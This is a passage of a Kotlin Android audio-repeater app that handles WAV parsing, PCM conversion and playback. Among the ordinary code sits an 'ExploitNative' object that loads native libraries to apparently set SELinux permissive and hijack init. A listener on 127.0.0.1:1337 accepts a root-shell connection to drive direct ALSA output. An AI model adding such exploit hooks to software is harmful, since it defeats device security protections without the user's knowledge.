                        minOf(remainingMillis, MEDIA_PLAYER_POLL_INTERVAL_MILLIS),
                        TimeUnit.MILLISECONDS
                    )
                ) {
                    break
                }
            }

            failure.get()?.let { error(it) }
            Log.i(LOG_TAG, "MediaPlayer fallback complete file=${item.displayName}")
        } finally {
            effect?.close()
            if (currentMediaPlayer === mediaPlayer) {
                currentMediaPlayer = null
            }
            releaseMediaPlayer(mediaPlayer)
        }
    }

    private fun waitBeforeNext(
        runId: Int,
        delayMillis: Long,
        nextItem: QueueItem,
        nextRepeat: Int
    ) {
        if (stopped) return
        if (delayMillis <= 0L) return

        postState(
            PlaybackUiState.Waiting(
                currentUri = nextItem.sourceUri,
                currentDisplayName = nextItem.displayName,
                nextRepeat = nextRepeat,
                totalRepeats = nextItem.repeatCount
            ),
            runId = runId
        )

        val endTime = SystemClock.elapsedRealtime() + delayMillis
        while (!stopped) {
            val remainingMillis = endTime - SystemClock.elapsedRealtime()
            if (remainingMillis <= 0L) return
            Thread.sleep(minOf(remainingMillis, DELAY_POLL_INTERVAL_MILLIS))
        }
    }

    private fun writePcm16AudioData(
        file: File,
        wavSpec: WavPcmSpec,
        writeBuffer: (ByteArray, Int) -> Unit
    ): Long {
        val inputBufferSize = (AUDIO_COPY_BUFFER_SIZE / wavSpec.frameSize) * wavSpec.frameSize
        if (inputBufferSize <= 0) error("Invalid wav frame size: ${wavSpec.frameSize}")

        val inputBuffer = ByteArray(inputBufferSize)
        val maxFramesPerChunk = inputBufferSize / wavSpec.frameSize
        val outputBuffer = ByteArray(maxFramesPerChunk * wavSpec.channelCount * PCM_16BIT_BYTES_PER_SAMPLE)
        var framesWritten = 0L

        FileInputStream(file).use { input ->
            input.skipFully(wavSpec.dataOffset)
            var remainingBytes = wavSpec.dataSize

            while (remainingBytes > 0 && !stopped) {
                val bytesToRead = minOf(inputBufferSize.toLong(), remainingBytes).toInt()
                input.readFully(inputBuffer, bytesToRead)
                if (bytesToRead % wavSpec.frameSize != 0) {
                    error("wav data is not aligned to frame size")
                }

                val frameCount = bytesToRead / wavSpec.frameSize
                val outputBytes = convertToPcm16(inputBuffer, frameCount, wavSpec, outputBuffer)
                writeBuffer(outputBuffer, outputBytes)
                framesWritten += frameCount.toLong()
                remainingBytes -= bytesToRead.toLong()
            }
        }

        return framesWritten
    }

    private fun convertToPcm16(
        inputBuffer: ByteArray,
        frameCount: Int,
        wavSpec: WavPcmSpec,
        outputBuffer: ByteArray
    ): Int {
        val inputBytesPerSample = wavSpec.bitsPerSample / 8
        var outputOffset = 0

        for (frameIndex in 0 until frameCount) {
            val frameOffset = frameIndex * wavSpec.frameSize
            for (channelIndex in 0 until wavSpec.channelCount) {
                val sampleOffset = frameOffset + channelIndex * inputBytesPerSample
                val sample16 = when (wavSpec.audioFormat) {
                    WAV_FORMAT_PCM -> readIntegerPcmAs16Bit(inputBuffer, sampleOffset, wavSpec.bitsPerSample)
                    WAV_FORMAT_IEEE_FLOAT -> readFloatPcmAs16Bit(inputBuffer, sampleOffset, wavSpec.bitsPerSample)
                    else -> error("Unsupported wav audio format: ${wavSpec.audioFormat}")
                }

                outputBuffer[outputOffset] = (sample16 and 0xff).toByte()
                outputBuffer[outputOffset + 1] = ((sample16 shr 8) and 0xff).toByte()
                outputOffset += PCM_16BIT_BYTES_PER_SAMPLE
            }
        }

        return outputOffset
    }

    private fun readIntegerPcmAs16Bit(buffer: ByteArray, offset: Int, bitsPerSample: Int): Int {
        return when (bitsPerSample) {
            8 -> {
                val unsignedSample = buffer[offset].toInt() and 0xff
                (unsignedSample - 128) shl 8
            }
            16 -> {
                val low = buffer[offset].toInt() and 0xff
                val high = buffer[offset + 1].toInt()
                ((high shl 8) or low).toShort().toInt()
            }
            24 -> {
                val raw = (buffer[offset].toInt() and 0xff) or
                    ((buffer[offset + 1].toInt() and 0xff) shl 8) or
                    ((buffer[offset + 2].toInt() and 0xff) shl 16)
                val signed = if ((raw and PCM_24BIT_SIGN_BIT) != 0) {
                    raw or PCM_24BIT_SIGN_EXTEND
                } else {
                    raw
                }
                signed shr 8
            }
            32 -> {
                val raw = (buffer[offset].toInt() and 0xff) or
                    ((buffer[offset + 1].toInt() and 0xff) shl 8) or
                    ((buffer[offset + 2].toInt() and 0xff) shl 16) or
                    (buffer[offset + 3].toInt() shl 24)
                raw shr 16
            }
            else -> error("${bitsPerSample}bit PCM wav is not supported")
        }
    }

    private fun readFloatPcmAs16Bit(buffer: ByteArray, offset: Int, bitsPerSample: Int): Int {
        if (bitsPerSample != 32) error("${bitsPerSample}bit float wav is not supported")

        val bits = (buffer[offset].toInt() and 0xff) or
            ((buffer[offset + 1].toInt() and 0xff) shl 8) or
            ((buffer[offset + 2].toInt() and 0xff) shl 16) or
            (buffer[offset + 3].toInt() shl 24)
        val sample = Float.fromBits(bits).coerceIn(-1f, 1f)
        val scaled = if (sample < 0f) sample * 32768f else sample * 32767f
        return scaled.roundToInt().coerceIn(Short.MIN_VALUE.toInt(), Short.MAX_VALUE.toInt())
    }

    private fun writePcm16Silence(
        wavSpec: WavPcmSpec,
        delayMillis: Long,
        writeBuffer: (ByteArray, Int) -> Unit
    ): Long {
        val silenceFrameCount = delayMillisToFrameCount(delayMillis, wavSpec.sampleRate)
        if (silenceFrameCount <= 0L) return 0L

        val outputFrameSize = wavSpec.channelCount * PCM_16BIT_BYTES_PER_SAMPLE
        val framesPerBuffer = maxOf(1, AUDIO_COPY_BUFFER_SIZE / outputFrameSize)
        val silenceBuffer = ByteArray(framesPerBuffer * outputFrameSize)
        var remainingFrames = silenceFrameCount

        while (remainingFrames > 0L && !stopped) {
            val framesToWrite = minOf(framesPerBuffer.toLong(), remainingFrames).toInt()
            val bytesToWrite = framesToWrite * outputFrameSize
            writeBuffer(silenceBuffer, bytesToWrite)
            remainingFrames -= framesToWrite.toLong()
        }

        return silenceFrameCount - remainingFrames
    }

    private fun writeFully(audioTrack: AudioTrack, buffer: ByteArray, byteCount: Int) {
        var offset = 0
        while (offset < byteCount && !stopped) {
            val written = audioTrack.write(
                buffer,
                offset,
                byteCount - offset,
                AudioTrack.WRITE_BLOCKING
            )
            if (written < 0) error("AudioTrack write failed: $written")
            offset += written
        }
    }

    private fun writeFully(
        stream: NativeAaudioStream,
        buffer: ByteArray,
        byteCount: Int,
        initialOffset: Int = 0
    ) {
        var offset = initialOffset
        while (offset < byteCount && !stopped) {
            val written = stream.write(buffer, offset, byteCount - offset)
            if (written <= 0) error("AAudio write made no progress: $written")
            offset += written
        }
    }

    private fun delayMillisToFrameCount(delayMillis: Long, sampleRate: Int): Long {
        return (delayMillis * sampleRate) / MILLIS_PER_SECOND
    }

    private fun waitForAudioTrackDrain(audioTrack: AudioTrack, framesWritten: Long, sampleRate: Int) {
        val timeoutMillis = ((framesWritten * MILLIS_PER_SECOND) / sampleRate) + AUDIO_DRAIN_TIMEOUT_GRACE_MILLIS
        val deadline = SystemClock.elapsedRealtime() + timeoutMillis
        while (!stopped) {
            val playedFrames = audioTrack.playbackHeadPosition.toLong() and 0xffffffffL
            if (playedFrames >= framesWritten) return
            if (SystemClock.elapsedRealtime() >= deadline) {
                Log.w(
                    LOG_TAG,
                    "AudioTrack drain timeout playedFrames=$playedFrames framesWritten=$framesWritten"
                )
                return
            }
            Thread.sleep(AUDIO_DRAIN_POLL_INTERVAL_MILLIS)
        }
    }

    private fun waitForAaudioDrain(
        stream: NativeAaudioStream,
        framesWritten: Long,
        sampleRate: Int
    ) {
        val timeoutMillis =
            ((framesWritten * MILLIS_PER_SECOND) / sampleRate) + AUDIO_DRAIN_TIMEOUT_GRACE_MILLIS
        val deadline = SystemClock.elapsedRealtime() + timeoutMillis
        while (!stopped) {
            val framesRead = stream.framesRead()
            if (framesRead >= framesWritten) return
            if (SystemClock.elapsedRealtime() >= deadline) {
                Log.w(
                    LOG_TAG,
                    "AAudio drain timeout framesRead=$framesRead framesWritten=$framesWritten"
                )
                return
            }
            Thread.sleep(AUDIO_DRAIN_POLL_INTERVAL_MILLIS)
        }
    }

    private fun createPcm16AudioTrack(
        wavSpec: WavPcmSpec,
        useLowLatency: Boolean = false
    ): AudioTrack {
        val minBufferSize = AudioTrack.getMinBufferSize(
            wavSpec.sampleRate,
            wavSpec.channelMask,
            AudioFormat.ENCODING_PCM_16BIT
        )
        if (minBufferSize <= 0) {
            error("Invalid AudioTrack buffer size: $minBufferSize")
        }

        val pcm16BytesPerSecond = wavSpec.sampleRate * wavSpec.channelCount * PCM_16BIT_BYTES_PER_SAMPLE
        val bufferSize = if (useLowLatency) {
            minBufferSize
        } else {
            maxOf(minBufferSize, pcm16BytesPerSecond / 10)
        }
        val builder = AudioTrack.Builder()
            .setAudioAttributes(
                activeProcessing.audioAttributes()
            )
            .setAudioFormat(
                AudioFormat.Builder()
                    .setEncoding(AudioFormat.ENCODING_PCM_16BIT)
                    .setSampleRate(wavSpec.sampleRate)
                    .setChannelMask(wavSpec.channelMask)
                    .build()
            )
            .setBufferSizeInBytes(bufferSize)
            .setTransferMode(AudioTrack.MODE_STREAM)
        if (useLowLatency) {
            builder.setPerformanceMode(AudioTrack.PERFORMANCE_MODE_LOW_LATENCY)
        }
        val audioTrack = builder.build()

        if (audioTrack.state != AudioTrack.STATE_INITIALIZED) {
            audioTrack.release()
            error("AudioTrack initialization failed")
        }
        Log.i(
            LOG_TAG,
            "AudioTrack created sampleRate=${wavSpec.sampleRate} channelMask=${wavSpec.channelMask} " +
                "encoding=${AudioFormat.ENCODING_PCM_16BIT} bufferSize=$bufferSize " +
                "requestedLowLatency=$useLowLatency actualPerformanceMode=${audioTrack.performanceMode}"
        )
        return audioTrack
    }

    private fun stopCurrentTrack() {
        currentRootAlsaProcess?.let { process ->
            runCatching { process.destroyForcibly() }
            currentRootAlsaProcess = null
        }
        currentRouteAssistTrack?.let { track ->
            releaseAudioTrack(track)
            currentRouteAssistTrack = null
        }
        currentRouteAssistThread?.let { thread ->
            thread.interrupt()
            currentRouteAssistThread = null
        }
        currentRootAlsaProfile?.let { profile ->
            currentRootAlsaProfile = null
            val cleanupThread = Thread(
                {
                    val result = runRootAlsaCleanup(profile)
                    Log.i(
                        LOG_TAG,
                        "ALSA stop cleanup exit=${result.first} output=${result.second.trim()}"
                    )
                },
                "AudioRepeater-ALSA-cleanup"
            )
            currentRootAlsaCleanupThread = cleanupThread
            cleanupThread.start()
        }
        currentAaudioStream?.let { stream ->
            runCatching { stream.requestStop() }
            currentAaudioStream = null
        }
        currentTrack?.let { track ->
            releaseAudioTrack(track)
            currentTrack = null
        }
        currentMediaPlayer?.let { mediaPlayer ->
            releaseMediaPlayer(mediaPlayer)
            currentMediaPlayer = null
        }
    }

    private fun releaseAudioTrack(audioTrack: AudioTrack) {
        runCatching { audioTrack.pause() }
        runCatching { audioTrack.flush() }
        runCatching { audioTrack.release() }
    }

    private fun releaseMediaPlayer(mediaPlayer: MediaPlayer) {
        runCatching {
            if (mediaPlayer.isPlaying) {
                mediaPlayer.stop()
            }
        }
        runCatching { mediaPlayer.release() }
    }

    private fun postState(state: PlaybackUiState, runId: Int?) {
        handler.post {
            if (runId == null || runId == playbackRunId) {
                onStateChanged(state)
            }
        }
    }

    private fun postPathStatus(status: String, runId: Int) {
        handler.post {
            if (runId == playbackRunId) {
                onPathStatusChanged(status)
            }
        }
    }

    private fun postRecordingState(state: RecordingUiState, runId: Int) {
        handler.post {
            if (runId == playbackRunId) {
                onRecordingStateChanged(state)
            }
        }
    }

    private fun postError(message: String, runId: Int) {
        Log.e(LOG_TAG, message)
        handler.post {
            if (runId == playbackRunId) {
                onError(message)
            }
        }
    }
}

private object ExploitNative {
    init {
        System.loadLibrary("a2m_perm")
        System.loadLibrary("a2m_s34")
    }

    external fun applyPermissive(workdir: String): Int

    external fun runInitHijack(workdir: String): Int
}

/**
 * Process-lifetime holder for the 127.0.0.1:1337 listener. Reused across every
 * play()/activity recreation within a process so we never re-bind (a leftover
 * root-shell connection or an old listener from a previous run would otherwise
 * make a fresh bind fail with EADDRINUSE). Only the process death releases it.
 */
private object InitHijackListenerHolder {
    @Volatile
    private var server: ServerSocket? = null

    @Synchronized
    fun acquire(): ServerSocket {
        server?.let { existing ->
            if (!existing.isClosed) return existing
        }
        val created = ServerSocket()
        created.reuseAddress = true
        created.bind(
            java.net.InetSocketAddress(
                InetAddress.getByName(INIT_HIJACK_LOOPBACK_HOST),
                INIT_HIJACK_LISTEN_PORT
            ),
            INIT_HIJACK_LISTEN_BACKLOG
        )
        created.soTimeout = INIT_HIJACK_ACCEPT_POLL_MILLIS
        server = created
        Log.i(LOG_TAG, "A2M_INIT_HIJACK_LISTENER bound 127.0.0.1:$INIT_HIJACK_LISTEN_PORT")
        return created
    }
}

private fun parseWavPcmFile(file: File): WavPcmSpec {
    RandomAccessFile(file, "r").use { input ->
        if (input.readFourCc() != "RIFF") error("Missing RIFF header")
        input.readUnsignedIntLe()
        if (input.readFourCc() != "WAVE") error("Missing WAVE header")

        var formatChunk: WavFormatChunk? = null
        var dataOffset: Long? = null
        var dataSize: Long? = null

        while (input.filePointer + WAV_CHUNK_HEADER_SIZE <= input.length()) {
            val chunkId = input.readFourCc()
            val chunkSize = input.readUnsignedIntLe()
            val chunkDataOffset = input.filePointer

            when (chunkId) {
                "fmt " -> {
                    formatChunk = input.readWavFormatChunk(chunkSize)
                }
                "data" -> {
                    dataOffset = chunkDataOffset
                    dataSize = chunkSize
                }
            }

            val paddedChunkSize = chunkSize + (chunkSize % 2L)
            input.seek((chunkDataOffset + paddedChunkSize).coerceAtMost(input.length()))
        }

        val resolvedFormatChunk = formatChunk ?: error("Missing fmt chunk")
        val resolvedDataOffset = dataOffset ?: error("Missing data chunk")
        val resolvedDataSize = dataSize ?: error("Missing data chunk")

        if (resolvedFormatChunk.channelCount !in 1..2) {
            error("Unsupported WAV channel count: ${resolvedFormatChunk.channelCount}")
        }
        if (resolvedFormatChunk.bitsPerSample % 8 != 0) {
            error("Unsupported WAV bit depth: ${resolvedFormatChunk.bitsPerSample}")
        }

        val expectedFrameSize = resolvedFormatChunk.channelCount * (resolvedFormatChunk.bitsPerSample / 8)
        if (resolvedFormatChunk.blockAlign != expectedFrameSize) {
            error("Invalid WAV block alignment")
        }

        val encoding = when {
            resolvedFormatChunk.audioFormat == WAV_FORMAT_PCM && resolvedFormatChunk.bitsPerSample == 8 -> {
                AudioFormat.ENCODING_PCM_8BIT
            }
            resolvedFormatChunk.audioFormat == WAV_FORMAT_PCM && resolvedFormatChunk.bitsPerSample == 16 -> {
                AudioFormat.ENCODING_PCM_16BIT
            }
            resolvedFormatChunk.audioFormat == WAV_FORMAT_PCM && resolvedFormatChunk.bitsPerSample == 24 -> {
                AudioFormat.ENCODING_PCM_24BIT_PACKED
            }
            resolvedFormatChunk.audioFormat == WAV_FORMAT_PCM && resolvedFormatChunk.bitsPerSample == 32 -> {
                AudioFormat.ENCODING_PCM_32BIT
            }
            resolvedFormatChunk.audioFormat == WAV_FORMAT_IEEE_FLOAT && resolvedFormatChunk.bitsPerSample == 32 -> {
                AudioFormat.ENCODING_PCM_FLOAT
            }
            else -> error("Only PCM 8/16/24/32-bit or float32 WAV files are supported")
        }

        return WavPcmSpec(
            sampleRate = resolvedFormatChunk.sampleRate,
            channelMask = resolvedFormatChunk.toAudioTrackChannelMask(),
            channelCount = resolvedFormatChunk.channelCount,
            audioFormat = resolvedFormatChunk.audioFormat,
            bitsPerSample = resolvedFormatChunk.bitsPerSample,
            encoding = encoding,
            frameSize = expectedFrameSize,
            averageBytesPerSecond = resolvedFormatChunk.averageBytesPerSecond,
            dataOffset = resolvedDataOffset,
            dataSize = resolvedDataSize
        )
    }
}

private fun RandomAccessFile.readFourCc(): String {
    val bytes = ByteArray(4)
    readFully(bytes)
    return String(bytes, StandardCharsets.US_ASCII)
}

private fun RandomAccessFile.readWavFormatChunk(chunkSize: Long): WavFormatChunk {
    if (chunkSize < WAV_MIN_FMT_CHUNK_SIZE) error("WAV fmt chunk is too short")

    val baseAudioFormat = readUnsignedShortLe()
    val channelCount = readUnsignedShortLe()
    val sampleRate = readUnsignedIntLe().toInt()
    val averageBytesPerSecond = readUnsignedIntLe().toInt()
    val blockAlign = readUnsignedShortLe()
    val bitsPerSample = readUnsignedShortLe()

    if (baseAudioFormat != WAV_FORMAT_EXTENSIBLE) {
        return WavFormatChunk(
            audioFormat = baseAudioFormat,
            channelCount = channelCount,
            sampleRate = sampleRate,
            averageBytesPerSecond = averageBytesPerSecond,
            blockAlign = blockAlign,
            bitsPerSample = bitsPerSample,
            channelMask = null
        )
    }

    if (chunkSize < WAV_EXTENSIBLE_FMT_CHUNK_SIZE) {
        error("Extended WAV fmt chunk is too short")
    }

    val extensionSize = readUnsignedShortLe()
    if (extensionSize < WAV_EXTENSIBLE_MIN_EXTENSION_SIZE) {
        error("Extended WAV fmt information is incomplete")
    }

    readUnsignedShortLe()
    val channelMask = readUnsignedIntLe().toInt()
    val subFormat = readWavSubFormat()

    return WavFormatChunk(
        audioFormat = subFormat,
        channelCount = channelCount,
        sampleRate = sampleRate,
        averageBytesPerSecond = averageBytesPerSecond,
        blockAlign = blockAlign,
        bitsPerSample = bitsPerSample,
        channelMask = channelMask
    )
}

private fun RandomAccessFile.readWavSubFormat(): Int {
    val first = readUnsignedShortLe()
    val guidTail = ByteArray(WAV_SUBFORMAT_GUID_TAIL.size)
    readFully(guidTail)
    if (!guidTail.contentEquals(WAV_SUBFORMAT_GUID_TAIL)) {
        error("Unsupported WAV subformat")
    }
    return first
}

private fun WavFormatChunk.toAudioTrackChannelMask(): Int {
    return when (channelCount) {
        1 -> AudioFormat.CHANNEL_OUT_MONO
        2 -> {
            when (channelMask) {
                null, 0, WAV_CHANNEL_MASK_STEREO -> AudioFormat.CHANNEL_OUT_STEREO
                WAV_CHANNEL_MASK_MONO -> AudioFormat.CHANNEL_OUT_MONO
                else -> AudioFormat.CHANNEL_OUT_STEREO
            }
        }
        else -> error("Unsupported WAV channel count: $channelCount")
    }
}

private fun RandomAccessFile.readUnsignedShortLe(): Int {
    val first = read()
    val second = read()
    if (first < 0 || second < 0) throw EOFException()
    return first or (second shl 8)
}

private fun RandomAccessFile.readUnsignedIntLe(): Long {
    val first = read()
    val second = read()
    val third = read()
    val fourth = read()
    if (first < 0 || second < 0 || third < 0 || fourth < 0) throw EOFException()
    return (first.toLong() or
        (second.toLong() shl 8) or
        (third.toLong() shl 16) or
        (fourth.toLong() shl 24)) and 0xffffffffL
}

private fun FileInputStream.skipFully(byteCount: Long) {
    var remaining = byteCount
    while (remaining > 0) {
        val skipped = skip(remaining)
        if (skipped > 0) {
            remaining -= skipped
        } else if (read() >= 0) {
            remaining -= 1
        } else {
            throw EOFException()
        }
    }
}

private fun FileInputStream.readFully(buffer: ByteArray, byteCount: Int) {
    var offset = 0
    while (offset < byteCount) {
        val bytesRead = read(buffer, offset, byteCount - offset)
        if (bytesRead < 0) throw EOFException("Unexpected end of wav data")
        offset += bytesRead
    }
}

private fun OutputStream.writePcm16WavHeader(
    sampleRate: Int,
    channelCount: Int,
    dataBytes: Long
) {
    val blockAlign = channelCount * PCM_16BIT_BYTES_PER_SAMPLE
    val byteRate = sampleRate * blockAlign
    write("RIFF".toByteArray(StandardCharsets.US_ASCII))
    writeUnsignedIntLe(36L + dataBytes)
    write("WAVE".toByteArray(StandardCharsets.US_ASCII))
    write("fmt ".toByteArray(StandardCharsets.US_ASCII))
    writeUnsignedIntLe(16)
    writeUnsignedShortLe(WAV_FORMAT_PCM)
    writeUnsignedShortLe(channelCount)
    writeUnsignedIntLe(sampleRate.toLong())
    writeUnsignedIntLe(byteRate.toLong())
    writeUnsignedShortLe(blockAlign)
    writeUnsignedShortLe(16)
    write("data".toByteArray(StandardCharsets.US_ASCII))
    writeUnsignedIntLe(dataBytes)
}

private fun File.writeTestTokenWav(samples: ShortArray) {
    parentFile?.mkdirs()
    outputStream().buffered().use { output ->
        output.writePcm16WavHeader(TestTokenSignal.SAMPLE_RATE, 1, 2L * samples.size)
        samples.forEach { output.writeUnsignedShortLe(it.toInt()) }
    }
}

private fun OutputStream.writeIntegerPcmWavHeader(
    sampleRate: Int,
    channelCount: Int,
    bitsPerSample: Int,
    dataBytes: Long
) {
    require(bitsPerSample in ROOT_ALSA_PASSTHROUGH_BITS)
    val bytesPerSample = bitsPerSample / 8
    val blockAlign = channelCount * bytesPerSample
    val byteRate = sampleRate * blockAlign
    write("RIFF".toByteArray(StandardCharsets.US_ASCII))
    writeUnsignedIntLe(36L + dataBytes)
    write("WAVE".toByteArray(StandardCharsets.US_ASCII))
    write("fmt ".toByteArray(StandardCharsets.US_ASCII))
    writeUnsignedIntLe(16)
    writeUnsignedShortLe(WAV_FORMAT_PCM)
    writeUnsignedShortLe(channelCount)
    writeUnsignedIntLe(sampleRate.toLong())
    writeUnsignedIntLe(byteRate.toLong())
    writeUnsignedShortLe(blockAlign)
    writeUnsignedShortLe(bitsPerSample)
    write("data".toByteArray(StandardCharsets.US_ASCII))
    writeUnsignedIntLe(dataBytes)
}

private fun OutputStream.writeUnsignedShortLe(value: Int) {
    write(value and 0xff)
    write((value ushr 8) and 0xff)
}

private fun OutputStream.writeUnsignedIntLe(value: Long) {
    require(value in 0..WAV_UINT32_MAX)
    write((value and 0xff).toInt())
    write(((value ushr 8) and 0xff).toInt())
    write(((value ushr 16) and 0xff).toInt())
    write(((value ushr 24) and 0xff).toInt())
}

private fun Context.displayNameFor(uri: Uri): String? {
    return contentResolver.query(uri, arrayOf(OpenableColumns.DISPLAY_NAME), null, null, null)
        ?.use { cursor ->
            val nameIndex = cursor.getColumnIndex(OpenableColumns.DISPLAY_NAME)
            if (cursor.moveToFirst() && nameIndex >= 0) {
                cursor.getString(nameIndex)
            } else {
                null
            }
        }
}

private fun Context.persistReadAccess(uri: Uri) {
    runCatching {
        contentResolver.takePersistableUriPermission(
            uri,
            Intent.FLAG_GRANT_READ_URI_PERMISSION
        )
    }
}

private fun Context.importWavItems(
    uris: List<Uri>,
    knownUris: MutableSet<String>,
    repeatText: String
): ImportResult {
    val importedItems = mutableListOf<WavAudioItem>()
    var skippedCount = 0

    uris.forEach { uri ->
        val uriText = uri.toString()
        val displayName = displayNameFor(uri)
        val mimeType = contentResolver.getType(uri)
        if (!isWaveFile(displayName, mimeType) || !knownUris.add(uriText)) {
            skippedCount += 1
            return@forEach
        }

        val itemId = UUID.randomUUID().toString()
        val localPath = runCatching {
            persistReadAccess(uri)
            copyUriToAudioCache(uri = uri, itemId = itemId)
        }.getOrNull()

        if (localPath == null) {
            skippedCount += 1
            return@forEach
        }

        importedItems.add(
            WavAudioItem(
                uri = uriText,
                localPath = localPath,
                displayName = displayName ?: uri.lastPathSegment ?: "audio.wav",
                repeatText = repeatText,
                id = itemId
            )
        )
    }

    return ImportResult(
        items = importedItems,
        skippedCount = skippedCount
    )
}

private fun Context.copyUriToAudioCache(uri: Uri, itemId: String): String {
    val cacheDirectory = audioCacheDirectory().apply { mkdirs() }
    val targetFile = File(cacheDirectory, "$itemId.wav")
    try {
        contentResolver.openInputStream(uri)?.use { input ->
            targetFile.outputStream().use { output ->
                input.copyTo(output)
            }
        } ?: error("Unable to open audio input stream")
    } catch (exception: Exception) {
        targetFile.delete()
        throw exception
    }
    return targetFile.absolutePath
}

private fun Context.clearAudioCache() {
    audioCacheDirectory().deleteRecursively()
}

private fun Context.audioCacheDirectory(): File {
    return File(cacheDir, AUDIO_CACHE_DIRECTORY_NAME)
}

private fun deleteLocalFileIfOwned(item: WavAudioItem) {
    if (!item.deleteLocalFileOnRemove) return
    runCatching {
        File(item.localPath).delete()
    }
}

private fun Intent.debugAudioPaths(): List<String>? {
    val arrayPaths = getStringArrayExtra(DEBUG_AUDIO_PATHS_EXTRA)
        ?.mapNotNull { path -> path.trim().takeIf { it.isNotEmpty() } }
        ?.takeIf { paths -> paths.isNotEmpty() }
    if (arrayPaths != null) return arrayPaths

    val joinedPaths = getStringExtra(DEBUG_AUDIO_PATHS_EXTRA)
        ?.split('|', '\n', ',')
        ?.mapNotNull { path -> path.trim().takeIf { it.isNotEmpty() } }
        ?.takeIf { paths -> paths.isNotEmpty() }
    if (joinedPaths != null) return joinedPaths

    return getStringExtra(DEBUG_AUDIO_PATH_EXTRA)
        ?.trim()
        ?.takeIf { path -> path.isNotEmpty() }
        ?.let { path -> listOf(path) }
}

private fun createWavPickerIntent(): Intent {
    return Intent(Intent.ACTION_OPEN_DOCUMENT).apply {
        addCategory(Intent.CATEGORY_OPENABLE)
        type = WAV_PICKER_BASE_MIME_TYPE
        putExtra(Intent.EXTRA_ALLOW_MULTIPLE, true)
        putExtra(Intent.EXTRA_MIME_TYPES, WAV_PICKER_MIME_TYPES)
        putExtra(Intent.EXTRA_LOCAL_ONLY, false)
        putExtra(DOCUMENT_PICKER_SHOW_ADVANCED_EXTRA, true)
    }
}

private fun Intent.selectedDocumentUris(): List<Uri> {
    val uris = mutableListOf<Uri>()
    clipData?.let { selectedItems ->
        for (index in 0 until selectedItems.itemCount) {
            selectedItems.getItemAt(index).uri?.let { uri -> uris.add(uri) }
        }
    }
    data?.let { uri -> uris.add(uri) }
    return uris.distinctBy { uri -> uri.toString() }
}

private fun isWaveFile(displayName: String?, mimeType: String?): Boolean {
    val lowerName = displayName.orEmpty().lowercase(Locale.US)
    val lowerType = mimeType.orEmpty().lowercase(Locale.US)
    return lowerName.endsWith(".wav") ||
        lowerType == "audio/wav" ||
        lowerType == "audio/x-wav" ||
        lowerType == "audio/wave" ||
        lowerType == "audio/vnd.wave" ||
        lowerType.contains("wav")
}

private fun sanitizeRepeatInput(value: String): String {
    val digits = value.filter { it.isDigit() }.take(4)
    val trimmed = digits.trimStart('0')
    return trimmed.ifEmpty {
        if (digits.isEmpty()) "" else "0"
    }
}

private fun sanitizeDelayInput(value: String): String {
    val result = StringBuilder()
    var hasDecimalPoint = false
    var wholeDigits = 0
    var fractionDigits = 0

    value.replace(',', '.').forEach { char ->
        when {
            char.isDigit() && hasDecimalPoint && fractionDigits < MAX_DELAY_FRACTION_DIGITS -> {
                result.append(char)
                fractionDigits += 1
            }
            char.isDigit() && !hasDecimalPoint && wholeDigits < MAX_DELAY_WHOLE_DIGITS -> {
                result.append(char)
                wholeDigits += 1
            }
            char == '.' && !hasDecimalPoint -> {
                if (result.isEmpty()) {
                    result.append('0')
                }
                result.append('.')
                hasDecimalPoint = true
            }
        }
    }

    val sanitized = result.toString()
    if (sanitized.isEmpty()) return ""

    val parts = sanitized.split('.', limit = 2)
    val wholePart = parts[0].trimStart('0').ifEmpty { "0" }
    return if (parts.size == 1) {
        wholePart
    } else {
        "$wholePart.${parts[1]}"
    }
}

private fun String.toPositiveRepeatCountOrNull(): Int? {
    return toIntOrNull()?.takeIf { it > 0 }
}

private fun String.toDelayMillisOrNull(): Long? {
    val seconds = replace(',', '.').toDoubleOrNull()?.takeIf { it.isFinite() && it >= 0 }
        ?: return null
    return (seconds * 1000.0).roundToLong()
}

private const val AUDIO_CACHE_DIRECTORY_NAME = "selected-wav"
private const val MAX_PLAYBACK_RETRIES = 2
private const val RETRY_DELAY_MILLIS = 300L
private const val MAX_DELAY_WHOLE_DIGITS = 4
private const val MAX_DELAY_FRACTION_DIGITS = 3
private const val AUDIO_COPY_BUFFER_SIZE = 32 * 1024
private const val AUDIO_DRAIN_POLL_INTERVAL_MILLIS = 10L
private const val AUDIO_DRAIN_TIMEOUT_GRACE_MILLIS = 2_000L
private const val AAUDIO_NON_BLOCKING_TIMEOUT_NANOS = 0L
private const val DELAY_POLL_INTERVAL_MILLIS = 25L
private const val PCM_16BIT_BYTES_PER_SAMPLE = 2
private const val PCM_24BIT_SIGN_BIT = 0x00800000
private const val PCM_24BIT_SIGN_EXTEND = -0x01000000
private val ROOT_ALSA_PASSTHROUGH_BITS = setOf(16, 24, 32)
private const val MILLIS_PER_SECOND = 1_000L
private const val MEDIA_PLAYER_COMPLETION_GRACE_MILLIS = 3_000L
private const val MEDIA_PLAYER_DEFAULT_TIMEOUT_MILLIS = 60_000L
private const val MEDIA_PLAYER_POLL_INTERVAL_MILLIS = 50L
private const val LOG_TAG = "AudioRepeater"
private const val DEBUG_AUDIO_PATH_EXTRA = "debugAudioPath"
private const val DEBUG_AUDIO_PATHS_EXTRA = "debugAudioPaths"
private const val DEBUG_REPEAT_COUNT_EXTRA = "debugRepeatCount"
private const val DEBUG_SAME_DELAY_EXTRA = "debugSameDelay"
private const val DEBUG_DIFFERENT_DELAY_EXTRA = "debugDifferentDelay"
private const val DEBUG_AAUDIO_EXCLUSIVE_EXTRA = "debugUseAaudioExclusive"
private const val DEBUG_DIRECT_ALSA_EXTRA = "debugUseDirectAlsa"
private const val DEBUG_DIRECT_ALSA_INIT_HIJACK_EXTRA = "debugUseDirectAlsaInitHijack"
private const val DEBUG_LOW_LATENCY_AUDIOTRACK_EXTRA = "debugUseLowLatencyAudioTrack"
private const val DEBUG_FORCE_STEREO_ROUTE_ASSIST_EXTRA = "debugForceStereoRouteAssist"
private const val DEBUG_DIRECT_ALSA_PCM_DEVICE_EXTRA = "debugDirectAlsaPcmDevice"
private const val DEBUG_RECORD_UNPROCESSED_EXTRA = "debugRecordUnprocessed"
private const val PERSISTED_PLAYLIST_PREFERENCES = "persisted-playlist"
private const val PERSISTED_PLAYLIST_PATHS = "paths"
private const val PERSISTED_PLAYLIST_REPEAT_COUNT = "repeat-count"
private const val PERSISTED_PLAYLIST_SAME_DELAY = "same-delay"
private const val PERSISTED_PLAYLIST_DIFFERENT_DELAY = "different-delay"
private const val PERSISTED_PLAYLIST_AAUDIO = "aaudio"
private const val PERSISTED_PLAYLIST_DIRECT_ALSA = "direct-alsa"
